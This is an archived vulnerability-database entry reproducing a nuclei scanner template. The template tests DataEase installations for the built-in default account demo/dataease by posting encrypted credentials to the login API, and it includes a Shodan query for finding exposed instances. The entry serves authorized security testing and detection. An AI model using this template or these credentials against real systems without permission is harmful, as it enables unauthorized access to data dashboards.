---
title: 'dataease-default-login: Dataease - Default Login'
cve: ''
severity: 高危
type: ''
vendor: dataease_project
product: Dataease
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dataease/dataease-default-login.yaml
biupoc_url: https://poc.biu.life/ti/7bToJ7QpOhPoNXI7x2exluUX3ePf6_zEmsdFB9AC2CKPiqeSRoBSidfCpRm6PPhY91ry5Y_o06u47IGR
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dataease/dataease-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/dataease/dataease
- https://dataease.cn/docs/v2/faq/system_management/
- https://kb.fit2cloud.com/?p=b56de69d-9518-4a64-a63e-4c43e9a12b81
- https://bbs.fit2cloud.com/t/topic/3206
---

# dataease-default-login: Dataease - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7bToJ7QpOhPoNXI7x2exluUX3ePf6_zEmsdFB9AC2CKPiqeSRoBSidfCpRm6PPhY91ry5Y_o06u47IGR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dataease
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dataease has a built-in account demo/dataease, and many developers forget to delete or change the account password.As a result, many Dataease can log in with this built-in account.

## PoC

```yaml
id: dataease-default-login

info:
  name: Dataease - Default Login
  author: DhiyaneshDK
  severity: high
  description: |
    Dataease has a built-in account demo/dataease, and many developers forget to delete or change the account password.
    As a result, many Dataease can log in with this built-in account.
  reference:
    - https://github.com/dataease/dataease/issues/5995
  classification:
    cpe: cpe:2.3:a:dataease_project:dataease:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: dataease_project
    product: dataease
    shodan-query: html:"Dataease"
  tags: default-login,dataease,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/api/auth/login"

    headers:
      Content-Type: application/json

    body: |
      {
        "username": "HmFJtDmMa9MZjlWEpCNAo7Yh/hRBI7mrCRfFTok7wES7qcpIJ04x0OQXW5fwtL4WtN29408wyAupmtMjvvXjag==",
        "password": "sL+oQsnErJMYGiLyzXj/Hy2opaZcSnfjGtYtm48q8tdkkINxzTtAOFI2NgDoorchFE790vWQYIgo1CMyjJ2jnw==",
        "loginType": 0
      }

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"success":true'
          - '"token":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f98cb24d9f308d4743de4158e51114175933565e874fddfddab4c38681014d8b022062c6950a1ae96ab8004626e665b11144f43cf191b7fdf83d9cad6e68b1025405:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dataease-default-login-dataease-default-login.yaml`](../../pocs/2025/2025_dataease-default-login-dataease-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dataease/dataease-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/dataease/dataease-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/dataease/dataease
- https://dataease.cn/docs/v2/faq/system_management/
- https://kb.fit2cloud.com/?p=b56de69d-9518-4a64-a63e-4c43e9a12b81
- https://bbs.fit2cloud.com/t/topic/3206
